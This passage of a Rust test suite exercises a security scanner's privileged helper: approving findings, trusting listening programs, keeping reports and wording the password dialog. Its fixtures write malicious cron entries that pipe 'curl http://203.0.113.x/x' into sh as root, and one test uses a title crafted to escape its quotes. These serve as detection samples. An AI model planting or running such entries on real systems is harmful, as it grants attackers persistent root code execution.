        scanner::clock::local(scanner::clock::now() - jiff::SignedDuration::from_hours(24 * 40), scanner::clock::STAMP);
    fs::create_dir_all(&places.reports).expect("mkdir");
    let name = places.reports.join("report-20260101-0000.json");
    fs::write(&name, serde_json::to_vec(&report(old)).expect("json")).expect("write");
    let reply = handle(&request, Mode::Change, None, &places);
    assert!(!reply.ok, "{:?}", reply.error);
    // a recent one: accepted
    fs::write(
        &name,
        serde_json::to_vec(&report(scanner::clock::local(scanner::clock::now(), scanner::clock::STAMP))).expect("json"),
    )
    .expect("write");
    assert!(handle(&request, Mode::Change, None, &places).ok);
}

#[test]
fn a_report_that_is_not_one_vouches_for_nothing() {
    use scanner::Severity::High;
    let dir = folder();
    let places = places(dir.path());
    fs::create_dir_all(places.last_scan.parent().expect("folder")).expect("mkdir");
    for text in ["", "not json", "{\"findings\": []}", "{}"] {
        fs::write(&places.last_scan, text).expect("write");
        let reply = handle(&approve("NET-REVSHELL", "t", High, &[]), Mode::Change, None, &places);
        assert!(!reply.ok, "{text:?}");
    }
}

#[test]
fn a_program_is_trusted_only_for_an_unknown_listener_that_roots_own_report_holds() {
    use scanner::Severity::{High, Medium};
    let dir = folder();
    let places = places(dir.path());
    let trust = |name: &str| Request::TrustListenProcess { name: name.into() };
    // no report: refused, and nothing is written
    let reply = handle(&trust("python3"), Mode::Change, Some(1000), &places);
    assert!(
        !reply.ok && reply.error.as_deref().unwrap_or("").contains("no report that root wrote"),
        "{:?}",
        reply.error
    );
    assert!(!places.whitelist.exists());
    // a report with a listener of another program, and findings of other kinds that name the program
    keep_report(
        &places,
        vec![
            found("NET-LISTEN-UNKNOWN", "Unknown listening port tcp/8080 (node)", High, &["tcp/8080 node"])
                .program("node", Some("/usr/bin/node")),
            found("BASE-LISTEN-NEW", "New listening port(s) since the baseline: tcp/8123 (python3)", Medium, &[]),
            found("NET-OUTBOUND-UNUSUAL", "Unusual connection (python3)", Medium, &[]),
        ],
    );
    for name in ["python3", "no-such-program", "nod"] {
        let reply = handle(&trust(name), Mode::Change, Some(1000), &places);
        assert!(
            !reply.ok && reply.error.as_deref().unwrap_or("").contains("not in the last scan as administrator"),
            "{name}: {:?}",
            reply.error
        );
    }
    assert!(!places.whitelist.exists(), "nothing was written");
    // the program that has an unknown listener in the report can be trusted, and only that one
    assert!(handle(&trust("node"), Mode::Change, Some(1000), &places).ok);
    assert_eq!(Config::load(&places.whitelist).expect("load").trusted_by_you(), ["node"]);
    assert!(!handle(&trust("python3"), Mode::Change, Some(1000), &places).ok);
    // taking trust back needs no report: it only shows more
    assert!(handle(&Request::UntrustListenProcess { name: "node".into() }, Mode::Change, None, &places).ok);
}

#[test]
fn the_password_dialog_says_what_the_read_helper_writes() {
    let policy = fs::read_to_string("packaging/deb/org.scanner.helper.policy").expect("policy");
    assert!(!policy.contains("never changes the system"), "the scan keeps its report");
    assert!(policy.contains("/var/lib/scanner") && policy.contains("changes nothing on the system"));
    let man = fs::read_to_string("packaging/deb/scanner.1").expect("man page");
    assert!(man.contains("last-scan.json"));
}

#[test]
fn a_request_that_names_a_tool_or_a_module_twice_is_refused() {
    let twice = |request: &str| parse_request(request.as_bytes()).map(|_| ()).unwrap_err();
    let tools = twice(r#"{"request":"scan","modules":[],"tools":["debsums","debsums"],"deep_pid_scan":false}"#);
    assert!(tools.contains("twice"), "{tools}");
    let modules = twice(r#"{"request":"scan","modules":["kernel","kernel"],"tools":[],"deep_pid_scan":false}"#);
    assert!(modules.contains("twice"), "{modules}");
    assert!(
        parse_request(br#"{"request":"scan","modules":["kernel"],"tools":["debsums"],"deep_pid_scan":false}"#).is_ok()
    );
}

#[test]
fn all_the_tools_of_a_request_fit_in_the_helpers_time() {
    use scanner::helper::{tool_time_cap, HELPER_LIMIT, TIME_LIMIT};
    assert!(HELPER_LIMIT < TIME_LIMIT, "the helper ends before the window gives up");
    for tools in 1..=8 {
        let all = tool_time_cap(tools) * tools as u64;
        assert!(all <= HELPER_LIMIT.as_secs() - 5 * 60 || tool_time_cap(tools) == 60, "{tools} tools: {all} s");
    }
}

/// The programs the helper runs as root are the ones `available()` checks: the wrappers exec the
/// scanner, so the list must name it, and nothing the wrappers run may be left out of it.
#[test]
fn the_list_of_the_helpers_programs_names_what_the_wrappers_run() {
    let listed = scanner::helper::helper_programs();
    let folder = Path::new(env!("CARGO_MANIFEST_DIR")).join("packaging/deb");
    let wrappers: Vec<_> = fs::read_dir(&folder)
        .expect("packaging/deb")
        .filter_map(Result::ok)
        .filter(|e| e.file_name().to_string_lossy().starts_with("scan-helper-"))
        .collect();
    assert!(wrappers.len() >= 2, "both wrappers");
    for wrapper in wrappers {
        let text = fs::read_to_string(wrapper.path()).expect("wrapper");
        let run = text
            .lines()
            .find_map(|line| line.trim().strip_prefix("exec "))
            .and_then(|rest| rest.split_whitespace().next())
            .unwrap_or_else(|| panic!("{} has no exec line", wrapper.path().display()));
        assert!(
            listed.contains(&run),
            "{} runs {run}, which available() does not check: {listed:?}",
            wrapper.path().display()
        );
    }
    // and each wrapper is itself in the list, as the file that pkexec runs
    for wrapper in [scanner::helper::Mode::Read.wrapper(), scanner::helper::Mode::Change.wrapper()] {
        assert!(listed.contains(&wrapper), "{wrapper}");
    }
}

mod the_request_is_sent_while_the_reply_is_read {
    #![allow(clippy::disallowed_methods)]
    use scanner::helper::exchange;
    use std::process::Command;
    use std::time::{Duration, Instant};

    fn shell(script: &str) -> Command {
        let mut command = Command::new("/bin/sh");
        command.arg("-c").arg(script);
        command
    }

    #[test]
    fn a_helper_that_never_reads_its_input_ends_with_the_time_limit_not_in_a_blocked_write() {
        // far more than a pipe holds (64 KB): the write cannot finish while nothing reads
        let body = vec![b'x'; 600 * 1024];
        let started = Instant::now();
        let answer = exchange(shell("sleep 20"), body, Duration::from_secs(1));
        let took = started.elapsed();
        assert_eq!(answer.expect_err("no reply"), "the helper did not answer in time");
        assert!(took < Duration::from_secs(5), "the limit held: {took:?}");
    }

    #[test]
    fn a_helper_that_answers_without_reading_a_large_request_is_still_heard() {
        let body = vec![b'x'; 600 * 1024];
        let answer = exchange(shell(r#"echo '{"ok":false,"error":"refused at once"}'"#), body, Duration::from_secs(20));
        assert_eq!(answer.expect_err("refused"), "refused at once");
    }

    #[test]
    fn a_helper_that_reads_the_request_and_answers_works_as_before() {
        let body = br#"{"request":"x"}"#.to_vec();
        let answer = exchange(shell(r#"cat > /dev/null; echo '{"ok":true}'"#), body, Duration::from_secs(20));
        assert!(answer.expect("ok").ok);
    }

    #[test]
    fn the_friendly_messages_for_a_cancelled_or_refused_password_are_kept() {
        let denied = exchange(shell("exit 126"), vec![], Duration::from_secs(20)).expect_err("denied");
        assert!(denied.starts_with("not allowed"), "{denied}");
        let none = exchange(shell("exit 127"), vec![], Duration::from_secs(20)).expect_err("no agent");
        assert!(none.starts_with("no administrator password could be asked for"), "{none}");
    }
}

#[test]
fn trust_is_read_from_the_findings_fields_and_only_for_a_program_under_usr() {
    use scanner::Severity::Medium;
    let dir = folder();
    let places = places(dir.path());
    let listener = |title: &str, name: &str, path: Option<&str>| {
        let f = found("NET-LISTEN-UNKNOWN", title, Medium, &["tcp/8765"]);
        match path {
            Some(path) => f.program(name, Some(path)),
            None => f,
        }
    };
    let refused = |name: &str, places: &Places| {
        let reply = handle(&Request::TrustListenProcess { name: name.into() }, Mode::Change, Some(1000), places);
        assert!(!reply.ok, "{name} was trusted");
        reply.error.unwrap_or_default()
    };
    // a program of the person's own, in a home folder, called python3: no excuse to trust python3
    keep_report(
        &places,
        vec![listener("Unknown listening port tcp/8765 (python3)", "python3", Some("/home/u/bin/python3"))],
    );
    assert!(refused("python3", &places).contains("not in the last scan as administrator"));
    // a name with parentheses is the whole name, not what is between the last two
    keep_report(
        &places,
        vec![listener("Unknown listening port tcp/8765 (evil (sshd)", "evil (sshd", Some("/usr/bin/evil (sshd"))],
    );
    assert!(refused("sshd", &places).contains("not in the last scan as administrator"));
    // the path must be the program's own file under /usr, without ways out of it
    keep_report(&places, vec![listener("Unknown listening port tcp/8765 (node)", "node", Some("/usr/../home/u/node"))]);
    assert!(refused("node", &places).contains("not in the last scan as administrator"));
    keep_report(&places, vec![listener("Unknown listening port tcp/8765 (node)", "node", Some("/usr/bin/nodejs"))]);
    assert!(refused("node", &places).contains("not in the last scan as administrator"));
    // a report without the fields (made before they existed) vouches for nothing: scan again
    keep_report(&places, vec![listener("Unknown listening port tcp/8765 (node)", "node", None)]);
    assert!(refused("node", &places).contains("not in the last scan as administrator"));
    assert!(!places.whitelist.exists(), "nothing was written");
    // the same name from /usr: trusted
    keep_report(&places, vec![listener("Unknown listening port tcp/8765 (node)", "node", Some("/usr/bin/node"))]);
    assert!(handle(&Request::TrustListenProcess { name: "node".into() }, Mode::Change, Some(1000), &places).ok);
}

#[test]
fn the_whitelist_stays_readable_by_everyone_and_the_documents_say_why() {
    let dir = folder();
    let places = places(dir.path());
    assert!(
        handle(
            &Request::HideRule { rule: "INT-CLOCK".into(), confirm_rule_id: None },
            Mode::Change,
            Some(1000),
            &places
        )
        .ok
    );
    let mode = |p: &Path| {
        use std::os::unix::fs::PermissionsExt;
        fs::metadata(p).expect("meta").permissions().mode() & 0o777
    };
    assert_eq!(mode(&places.whitelist), 0o644);
    assert_eq!(mode(&scanner::config_update::record_path(&places.whitelist)), 0o644);
    assert!(
        handle(
            &Request::HideRule { rule: "INT-WTMP".into(), confirm_rule_id: None },
            Mode::Change,
            Some(1000),
            &places
        )
        .ok
    );
    assert_eq!(mode(&places.whitelist.with_extension("toml.bak")), 0o644);
    for doc in ["docs/usage.md", "docs/privilege-separation.md", "src/helper/mod.rs"] {
        let text = fs::read_to_string(doc).expect("doc");
        assert!(text.contains("readable by everyone") || text.contains("on purpose"), "{doc} does not say why");
    }
}

mod approvals_after_a_partial_scan {
    use super::*;
    use scanner::finding::Finding;

    fn scan(places: &Places, modules: &[&str]) -> scanner::report::Report {
        let request = Request::Scan {
            modules: modules.iter().map(|m| m.to_string()).collect(),
            tools: vec![],
            deep_pid_scan: false,
            baseline: None,
        };
        let reply = handle(&request, Mode::Read, Some(1000), places);
        assert!(reply.ok, "{:?}", reply.error);
        *reply.report.expect("report")
    }

    fn approve_it(f: &Finding) -> Request {
        Request::ApproveFinding {
            rule: f.rule.clone(),
            title: f.title.clone(),
            severity: f.severity,
            subjects: f.subjects.clone(),
        }
    }

    fn evil_cron(places: &Places) {
        let path = places.root.path("/etc/cron.d/evil");
        fs::create_dir_all(path.parent().expect("folder")).expect("mkdir");
        fs::write(path, "* * * * * root curl http://203.0.113.9/x | sh\n").expect("write");
    }

    #[test]
    fn a_scan_of_other_modules_does_not_take_away_what_an_earlier_scan_found() {
        let dir = folder();
        let places = places(dir.path());
        evil_cron(&places);
        let full = scan(&places, &["persistence"]);
        let finding = full.findings.iter().find(|f| f.rule.starts_with("PERS-CRON")).expect("a cron finding").clone();
        // a scan of one other module replaces the last scan
        let partial = scan(&places, &["kernel"]);
        assert!(!partial.findings.iter().any(|f| f.rule == finding.rule), "the other scan did not look at cron");
        // the finding can still be hidden: root's earlier scan holds it, and no newer scan covered cron
        let reply = handle(&approve_it(&finding), Mode::Change, Some(1000), &places);
        assert!(reply.ok, "{:?}", reply.error);
    }

    #[test]
    fn a_newer_scan_that_covered_the_module_and_no_longer_holds_it_vouches_for_nothing() {
        let dir = folder();
        let places = places(dir.path());
        evil_cron(&places);
        let first = scan(&places, &["persistence"]);
        let finding = first.findings.iter().find(|f| f.rule.starts_with("PERS-CRON")).expect("a cron finding").clone();
        // the file is gone, and a scan that covers cron says so
        fs::remove_file(places.root.path("/etc/cron.d/evil")).expect("remove");
        let second = scan(&places, &["persistence"]);
        assert!(!second.findings.iter().any(|f| f.rule == finding.rule));
        let reply = handle(&approve_it(&finding), Mode::Change, Some(1000), &places);
        assert!(!reply.ok, "approved in advance of a finding that is gone");
        assert!(reply.error.unwrap_or_default().contains("no longer holds it"), "says why");
        assert!(!places.whitelist.exists(), "nothing was written");
    }

    #[test]
    fn reports_are_read_newest_first_and_only_until_the_answer_is_settled() {
        let dir = folder();
        let places = places(dir.path());
        evil_cron(&places);
        for _ in 0..3 {
            scan(&places, &["kernel"]);
        }
        let last = scan(&places, &["persistence"]);
        let finding = last.findings.iter().find(|f| f.rule.starts_with("PERS-CRON")).expect("a cron finding");
        let before = scanner::helper::reports_read();
        let answer = scanner::helper::check_approval(
            &places,
            &finding.rule,
            &finding.title,
            finding.severity,
            &finding.subjects,
        );
        assert_eq!(answer, Ok(()));
        assert_eq!(scanner::helper::reports_read() - before, 1, "the last scan holds it");
    }

    #[test]
    fn only_the_newest_few_earlier_scans_are_kept_and_only_root_can_enter_the_folder() {
        use std::os::unix::fs::PermissionsExt;
        let dir = folder();
        let places = places(dir.path());
        for _ in 0..9 {
            scan(&places, &["kernel"]);
        }
        let earlier = places.last_scan.with_file_name("earlier-scans");
        assert_eq!(fs::read_dir(&earlier).expect("dir").count(), 6);
        assert_eq!(fs::metadata(&earlier).expect("meta").permissions().mode() & 0o777, 0o700);
    }
}

mod the_earlier_scans_are_kept_in_the_order_they_happened {
    use scanner::helper::{earlier_scans, newest_first};
    use std::fs;
    use std::time::{Duration, UNIX_EPOCH};

    fn file_at(dir: &std::path::Path, name: &str, seconds: u64) -> std::path::PathBuf {
        let path = dir.join(name);
        fs::write(&path, "{}").expect("write");
        fs::File::options()
            .write(true)
            .open(&path)
            .expect("open")
            .set_modified(UNIX_EPOCH + Duration::from_secs(seconds))
            .expect("time");
        path
    }

    #[test]
    fn by_when_they_were_written_not_by_what_their_names_sort_as() {
        let dir = tempfile::tempdir().expect("tempdir");
        // names as the old version made them: local time, `-1` for a name taken, and an hour that came twice
        // when the summer time ended (02:30 twice): the later scan has the name that sorts first
        let oldest = file_at(dir.path(), "20261025-023000.json", 100);
        let collided_later = file_at(dir.path(), "20261025-023000-1.json", 200);
        let hour_again = file_at(dir.path(), "20261025-013000.json", 300);
        let newest = file_at(dir.path(), "20261024-235959.json", 400);
        let order = newest_first(vec![oldest.clone(), collided_later.clone(), hour_again.clone(), newest.clone()]);
        assert_eq!(order, vec![newest, hour_again, collided_later, oldest]);
    }

    #[test]
    fn equal_times_are_told_apart_by_the_fixed_width_count_in_the_name() {
        let dir = tempfile::tempdir().expect("tempdir");
        let a = file_at(dir.path(), "00000000000000000001-0000.json", 50);
        let b = file_at(dir.path(), "00000000000000000001-0001.json", 50);
        let c = file_at(dir.path(), "00000000000000000001-0010.json", 50);
        assert_eq!(newest_first(vec![a.clone(), c.clone(), b.clone()]), vec![c, b, a]);
    }

    #[test]
    fn the_newest_are_the_ones_that_are_kept_when_there_are_too_many() {
        use scanner::helper::{handle, Mode, Request};
        let dir = tempfile::tempdir().expect("tempdir");
        let places = super::places(dir.path());
        // nine scans, each told apart by a finding that only it has: a file that only it has
        for i in 0..9 {
            let path = places.root.path(format!("/etc/cron.d/job{i}"));
            fs::create_dir_all(path.parent().expect("folder")).expect("mkdir");
            fs::write(path, format!("* * * * * root curl http://203.0.113.{i}/x | sh\n")).expect("write");
            let request = Request::Scan {
                modules: vec!["persistence".into()],
                tools: vec![],
                deep_pid_scan: false,
                baseline: None,
            };
            assert!(handle(&request, Mode::Read, Some(1000), &places).ok);
        }
        let kept = earlier_scans(&places.last_scan);
        assert_eq!(kept.len(), 6);
        // the last scan (job8) is the newest; the earlier ones are job7 down to job2
        let jobs = |p: &std::path::PathBuf| fs::read_to_string(p).expect("read").matches("/etc/cron.d/job").count();
        let counts: Vec<usize> = kept.iter().map(jobs).collect();
        assert!(counts.windows(2).all(|w| w[0] >= w[1]), "newest first: {counts:?}");
        assert!(counts[0] > counts[5], "{counts:?}");
        let oldest_kept = jobs(&kept[5]);
        assert!(oldest_kept >= 2, "the two oldest scans were the ones that went: {counts:?}");
    }
}

mod a_quicker_scan_does_not_make_a_deep_finding_gone {
    use super::*;
    use scanner::report::Report;
    use std::time::{Duration, UNIX_EPOCH};

    fn save(path: &Path, deep: bool, modules: &[&str], findings: Vec<scanner::finding::Finding>, seconds: u64) {
        let report = Report {
            generated_at: scanner::clock::local(scanner::clock::now(), scanner::clock::STAMP),
            modules: modules.iter().map(|m| m.to_string()).collect(),
            deep_pid_scan: deep,
            findings,
            ..Report::default()
        };
        fs::create_dir_all(path.parent().expect("folder")).expect("mkdir");
        fs::write(path, serde_json::to_vec(&report).expect("json")).expect("write");
        fs::File::options()
            .write(true)
            .open(path)
            .expect("open")
            .set_modified(UNIX_EPOCH + Duration::from_secs(seconds))
            .expect("time");
    }

    fn hidden_pid() -> scanner::finding::Finding {
        let mut f = found("NET-HIDDEN-PID", "Hidden process 4242", scanner::Severity::High, &["pid 4242"]);
        f.module = "net_proc".into();
        f
    }

    fn approve_it() -> Request {
        approve("NET-HIDDEN-PID", "Hidden process 4242", scanner::Severity::High, &["pid 4242"])
    }

    #[test]
    fn only_a_scan_that_looked_as_much_can_say_that_it_is_gone() {
        let dir = folder();
        let places = places(dir.path());
        // the night's deep scan found it (earlier); an ordinary scan of the same module after it did not look that deep
        let earlier = places.last_scan.with_file_name("earlier-scans/00000000000000000001-0000.json");
        save(&earlier, true, &["net_proc"], vec![hidden_pid()], 1_000_000);
        save(&places.last_scan, false, &["net_proc"], vec![], 2_000_000);
        let reply = handle(&approve_it(), Mode::Change, Some(1000), &places);
        assert!(reply.ok, "{:?}", reply.error);
        // a newer deep scan of the module that does not hold it: gone
        let dir = folder();
        let places = places_in(dir.path());
        let earlier = places.last_scan.with_file_name("earlier-scans/00000000000000000001-0000.json");
        save(&earlier, true, &["net_proc"], vec![hidden_pid()], 1_000_000);
        save(&places.last_scan, true, &["net_proc"], vec![], 2_000_000);
        let reply = handle(&approve_it(), Mode::Change, Some(1000), &places);
        assert!(!reply.ok);
        assert!(reply.error.unwrap_or_default().contains("no longer holds it"));
    }

    fn places_in(dir: &Path) -> Places {
        super::places(dir)
    }
}

mod what_the_password_dialog_shows {
    use super::*;
    use scanner::helper::{describe, is_what_was_shown};

    fn hide(rule: &str) -> Request {
        Request::HideRule { rule: rule.into(), confirm_rule_id: None }
    }

    #[test]
    fn is_the_request_in_words_and_a_hash_of_all_of_it() {
        let said = describe(&hide("NET-REVSHELL"));
        assert!(
            said.starts_with("Hide EVERY finding of the rule NET-REVSHELL (it can find something High or Critical) ["),
            "{said}"
        );
        assert_eq!(said, describe(&hide("NET-REVSHELL")), "the same request, the same words");
        assert_ne!(said, describe(&hide("INT-CLOCK")));
        assert!(describe(&hide("INT-CLOCK")).starts_with("Hide EVERY finding of the rule INT-CLOCK ["));
        // what the words leave out is in the hash: another approval of the same finding for other subjects
        let approve_with = |subjects: &[&str]| Request::ApproveFinding {
            rule: "PERS-CRON-CMD".into(),
            title: "Suspicious cron job".into(),
            severity: scanner::Severity::High,
            subjects: subjects.iter().map(|s| s.to_string()).collect(),
        };
        assert_ne!(describe(&approve_with(&["/etc/cron.d/a"])), describe(&approve_with(&["/etc/cron.d/b"])));
        // a long title is cut in the words, and the hash still tells titles apart
        let long =
            |tail: &str| Request::UnapproveFinding { rule: "X-Y".into(), title: format!("{}{tail}", "a".repeat(200)) };
        assert_ne!(describe(&long("1")), describe(&long("2")));
    }

    #[test]
    fn says_the_rule_and_level_before_a_title_that_cannot_close_its_own_quote() {
        // a title made to look as if it ended, with another rule, level and hash after it
        let title = "Low thing\" (INFO-X, Info, 1 subject(s)) [0123456789ab] and \"more\"";
        let approve = |title: &str, severity| Request::ApproveFinding {
            rule: "NET-REVSHELL".into(),
            title: title.into(),
            severity,
            subjects: vec!["/tmp/x".into()],
        };
        let request = approve(title, scanner::Severity::Critical);
        let said = describe(&request);
        assert!(said.starts_with("Hide the finding of the rule NET-REVSHELL (Critical, 1 subject(s)): \""), "{said}");
        // two quotes around the title and two around the subject, and the hash after them is the only one
        assert_eq!(said.matches('"').count(), 4, "{said}");
        assert!(said.contains("\", about \"/tmp/x\" ["), "{said}");
        assert_eq!(said.matches('[').count(), 1, "{said}");
        assert!(said.contains("INFO-X, Info") && said.ends_with(']'), "{said}");
        let digest = &said[said.rfind('[').expect("hash") + 1..said.len() - 1];
        assert!(digest.len() == 32 && digest.bytes().all(|b| b.is_ascii_hexdigit()), "{said}");
        let unapprove = describe(&Request::UnapproveFinding { rule: "NET-REVSHELL".into(), title: title.into() });
        assert!(unapprove.starts_with("Stop hiding the finding of the rule NET-REVSHELL: \""), "{unapprove}");
        assert_eq!(unapprove.matches('"').count(), 2, "{unapprove}");
        // what the dialog showed still binds the request: another level is refused
        assert!(is_what_was_shown(Mode::Change, Some(&said), &request));
        assert!(!is_what_was_shown(Mode::Change, Some(&said), &approve(title, scanner::Severity::Low)));
        assert!(!is_what_was_shown(Mode::Change, Some(&said), &approve("Low thing", scanner::Severity::Critical)));
    }

    #[test]
    fn names_the_first_subject_shortened_and_without_its_secrets() {
        let about = |subjects: &[&str]| {
            describe(&Request::ApproveFinding {
                rule: "PROC-CMDLINE-CODE".into(),
                title: "A process".into(),
                severity: scanner::Severity::High,
                subjects: subjects.iter().map(|s| s.to_string()).collect(),
            })
        };
        let said = about(&["backup --password=hunter2hunter2 /srv", "other"]);
        assert!(!said.contains("hunter2") && said.contains("about \"backup --password="), "{said}");
        assert!(said.contains("/srv\" and 1 more ["), "{said}");
        // the same words in the window and in the helper, whichever of them has the scan's key
        scanner::redact::set_key(Some(b"a key".to_vec()));
        assert_eq!(about(&["backup --password=hunter2hunter2 /srv", "other"]), said);
        scanner::redact::set_key(None);
        // a very long one is cut, and the words come first and the hash last
        let long = about(&[&"/very/long".repeat(500)]);
        assert!(long.chars().count() < 300 && long.starts_with("Hide the finding of the rule "), "{long}");
        assert!(long.ends_with(']') && long.chars().rev().nth(33) == Some('['), "{long}");
        // and one that is cut still differs by its hash
        assert_ne!(long, about(&[&"/very/long".repeat(501)]));
        assert!(!about(&[]).contains("about"), "{}", about(&[]));
    }

    #[test]
    fn has_no_control_or_direction_characters() {
        let said = describe(&Request::TrustListenProcess { name: "node\u{1b}[2J\u{202e}x".into() });
        assert!(!said.chars().any(|c| c.is_control() || c == '\u{202e}'), "{said:?}");
        assert!(said.contains("node"), "{said}");
    }

    #[test]
    fn is_what_a_change_is_checked_against_and_a_look_is_not() {
        let shown = describe(&hide("INT-CLOCK"));
        assert!(is_what_was_shown(Mode::Change, Some(&shown), &hide("INT-CLOCK")));
        // a window that changed the request after the dialog came up
        assert!(!is_what_was_shown(Mode::Change, Some(&shown), &hide("NET-REVSHELL")));
        assert!(!is_what_was_shown(Mode::Change, Some(&shown), &Request::ShowEverything {}));
        // nothing shown, or something else: nothing is done
        assert!(!is_what_was_shown(Mode::Change, None, &hide("INT-CLOCK")));
        assert!(!is_what_was_shown(Mode::Change, Some(""), &hide("INT-CLOCK")));
        assert!(!is_what_was_shown(Mode::Change, Some("Hide a finding"), &hide("INT-CLOCK")));
        // a look shows a fixed text, whatever was passed
        let scan =
            Request::Scan { modules: vec!["kernel".into()], tools: vec![], deep_pid_scan: false, baseline: None };
        assert!(is_what_was_shown(Mode::Read, None, &scan));
    }

    #[test]
    fn the_window_passes_the_description_to_pkexec_for_a_change_only() {
        let source = fs::read_to_string("src/helper/window.rs").expect("source");
        assert!(source.contains("command.arg(describe(request))"));
        assert!(source.contains("request.mode() == Mode::Change"));
    }
}
